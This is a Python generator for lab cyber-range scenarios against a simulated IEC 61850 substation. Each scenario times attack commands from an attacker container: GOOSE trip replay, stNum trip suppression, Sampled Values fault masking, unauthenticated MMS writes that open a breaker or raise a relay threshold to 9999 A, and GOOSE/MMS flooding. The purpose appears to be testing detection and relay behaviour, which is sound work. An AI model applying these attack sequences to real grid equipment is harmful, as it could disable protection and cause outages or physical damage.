#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""range/scenarios generator for Stage 5 (vectors 2, 4, 5, 6).

Run once: python3 range/make_stage5_scenarios.py
Writes range/scenarios/stage5_*.json
"""
from __future__ import print_function

import json
import os

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "scenarios")

IFACES = ["enp0s3.10", "enp0s3.20", "enp0s3.30"]


def cmd(container, argv):
    return {"type": "command", "container": container, "cmd": argv}


def bg(container, shell):
    return {"type": "exec", "container": container,
            "cmd": ["sh", "-c", shell]}


def reset_actions(t0=0.2, threshold=300.0):
    """Clear fault, reset threshold, close breaker via legitimate control GOOSE."""
    acts = [
        {"at_s": t0, "type": "command", "container": "power_simulator",
         "cmd": ["python3", "-c",
                 "import socket;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);"
                 "s.sendto(b'CLEAR_FORCE_F1',('127.0.0.1',5006));"
                 "s.sendto(b'NORMAL_F1',('127.0.0.1',5006));s.close()"]},
        {"at_s": t0 + 0.2, "type": "exec", "container": "range_attacker",
         "cmd": ["./mms_attacker", "-h", "10.10.20.212", "-r",
                 "IED2_PROTLD1/PTRC1.ThresF1.setVal", "-v", str(threshold)]},
        {"at_s": t0 + 0.4, "type": "exec", "container": "range_attacker",
         "cmd": ["./mms_attacker", "-h", "10.10.20.213", "-r",
                 "IED3_BCULD1/XCBR1.Pos.stVal", "-b", "1"]},
        {"at_s": t0 + 0.6, "type": "exec", "container": "range_attacker",
         "cmd": ["./goose_attacker", "-i", "eth0", "-m", "ctrl", "-v", "1",
                 "-c", "3", "-p", "100"]},
    ]
    return acts


def fault(at, amps=600):
    return {"at_s": at, "type": "command", "container": "power_simulator",
            "cmd": ["python3", "-c",
                    "import socket;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);"
                    "s.sendto(b'FORCE_FAULT_F1 %d',('127.0.0.1',5006));s.close()" % amps]}


def scen(name, desc, pre_s, atk_s, post_s, atk_actions, pre_extra=None, post_extra=None):
    pre_actions = reset_actions() + (pre_extra or [])
    post_actions = reset_actions(0.2) + (post_extra or [])
    return {
        "schema": 1,
        "name": name,
        "description": desc,
        "ifaces": IFACES,
        "phases": [
            {"name": "pre", "duration_s": pre_s, "label": "NORMAL",
             "attack": None, "actions": pre_actions},
            {"name": "attack", "duration_s": atk_s, "label": "ATTACK",
             "attack": {"src_macs": ["02:42:09:10:00:01"],
                        "src_ips": ["10.10.20.217"],
                        "appids": [32769, 32772, 32776, 16384],
                        "protos": ["goose", "sv", "tcp"]},
             "actions": atk_actions},
            {"name": "post", "duration_s": post_s, "label": "NORMAL",
             "attack": None, "actions": post_actions},
        ],
    }


def main():
    os.makedirs(OUT, exist_ok=True)
    S = {}

    S["stage5_goose_replay"] = scen(
        "stage5_goose_replay",
        "Stage 5 / Vector 2: capture a real protection Trip GOOSE frame during a "
        "genuine fault, reset the breaker, then replay the stale frame.",
        5.0, 16.0, 6.0,
        [
            # Close the breaker first: the simulator only reports current while
            # CB1 is closed, so a fault applied earlier would be invisible.
            {"at_s": 0.5, "type": "exec", "container": "range_attacker",
             "cmd": ["./goose_attacker", "-i", "eth0", "-m", "ctrl", "-v", "1",
                     "-c", "3", "-p", "100"]},
            bg("range_attacker",
               "/app/goose_replay -i eth0 -a 0x8001 -w 4 -c 10 -p 100 -t 14 "
               ">/tmp/replay.log 2>&1 &"),
            fault(2.0),
            {"at_s": 4.5, "type": "command", "container": "power_simulator",
             "cmd": ["python3", "-c",
                     "import socket;s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM);"
                     "s.sendto(b'CLEAR_FORCE_F1',('127.0.0.1',5006));"
                     "s.sendto(b'NORMAL_F1',('127.0.0.1',5006));s.close()"]},
            {"at_s": 4.8, "type": "exec", "container": "range_attacker",
             "cmd": ["./goose_attacker", "-i", "eth0", "-m", "ctrl", "-v", "1",
                     "-c", "3", "-p", "100"]},
        ])

    S["stage5_stnum_suppress"] = scen(
        "stage5_stnum_suppress",
        "Stage 5 / Vector 2: hold the Trip control block at a very high stNum with "
        "trip=0, then trigger a genuine fault; tests whether the legitimate trip is "
        "suppressed by stNum ordering.",
        5.0, 12.0, 6.0,
        [
            bg("range_attacker",
               "/app/goose_attacker -i eth0 -m hold -n 2000000000 -c 700 -p 10 "
               ">/tmp/hold.log 2>&1 &"),
            fault(2.5),
        ])

    S["stage5_sv_mask"] = scen(
        "stage5_sv_mask",
        "Stage 5 / Vector 4: masking attack. Inject 200 A SV at high rate, then "
        "apply a genuine fault; tests whether the fake low current hides the fault.",
        5.0, 14.0, 6.0,
        [
            # Breaker must be closed before the fault, otherwise the simulator
            # reports zero current and there is nothing to mask.
            {"at_s": 0.5, "type": "exec", "container": "range_attacker",
             "cmd": ["./goose_attacker", "-i", "eth0", "-m", "ctrl", "-v", "1",
                     "-c", "3", "-p", "100"]},
            bg("range_attacker",
               "/app/sv_attacker -i eth0 -c 2000 -p 5 -v 200 >/tmp/mask.log 2>&1 &"),
            fault(2.5),
        ])

    S["stage5_mms_pos_open"] = scen(
        "stage5_mms_pos_open",
        "Stage 5 / Vector 5: unauthenticated MMS write to IED3_BCU XCBR1.Pos.stVal=false "
        "(open the breaker).",
        5.0, 8.0, 6.0,
        [
            {"at_s": 0.5, "type": "exec", "container": "range_attacker",
             "cmd": ["./mms_attacker", "-h", "10.10.20.213", "-r",
                     "IED3_BCULD1/XCBR1.Pos.stVal", "-b", "0"]},
        ])

    S["stage5_mms_9999"] = scen(
        "stage5_mms_9999",
        "Stage 5 / Vector 5: raise the overcurrent threshold 300 -> 9999 A over MMS, "
        "then apply a genuine fault; the relay should be silently disabled.",
        5.0, 12.0, 6.0,
        [
            {"at_s": 0.5, "type": "exec", "container": "range_attacker",
             "cmd": ["./mms_attacker", "-h", "10.10.20.212", "-r",
                     "IED2_PROTLD1/PTRC1.ThresF1.setVal", "-v", "9999"]},
            fault(2.5),
        ])

    S["stage5_dos_goose"] = scen(
        "stage5_dos_goose",
        "Stage 5 / Vector 6: GOOSE flooding on the process bus, then a genuine fault; "
        "measures trip latency and control-block heartbeat gaps under load.",
        5.0, 12.0, 6.0,
        [
            bg("range_attacker",
               "/app/dos_flood -m goose -i eth0 -d 10 -n 4 -r 4000 "
               ">/tmp/dos_goose.log 2>&1 &"),
            fault(4.0),
        ])

    S["stage5_dos_mms"] = scen(
        "stage5_dos_mms",
        "Stage 5 / Vector 6: MMS connection flooding against the protection IED, then "
        "a genuine fault; also probes a read-only MMS request under load.",
        5.0, 12.0, 6.0,
        [
            bg("range_attacker",
               "/app/dos_flood -m mms -t 10.10.20.212 -p 102 -d 10 -n 8 "
               ">/tmp/dos_mms.log 2>&1 &"),
            {"at_s": 2.0, "type": "exec", "container": "range_attacker",
             "cmd": ["sh", "-c",
                     "timeout 4 /app/mms_read 10.10.20.212 "
                     "IED2_PROTLD1/PTRC1.ThresF1.setVal SP"]},
            fault(4.5),
        ])

    S["stage5_fault_control"] = scen(
        "stage5_fault_control",
        "Stage 5 positive control: genuine fault with no attack. Establishes the "
        "baseline detect-to-open latency.",
        5.0, 10.0, 6.0,
        [fault(2.0)])

    for name, sc in S.items():
        p = os.path.join(OUT, name + ".json")
        with open(p, "w", encoding="utf-8") as fh:
            json.dump(sc, fh, indent=2, ensure_ascii=False)
        print("wrote", p)
    print("total scenarios:", len(S))


if __name__ == "__main__":
    main()
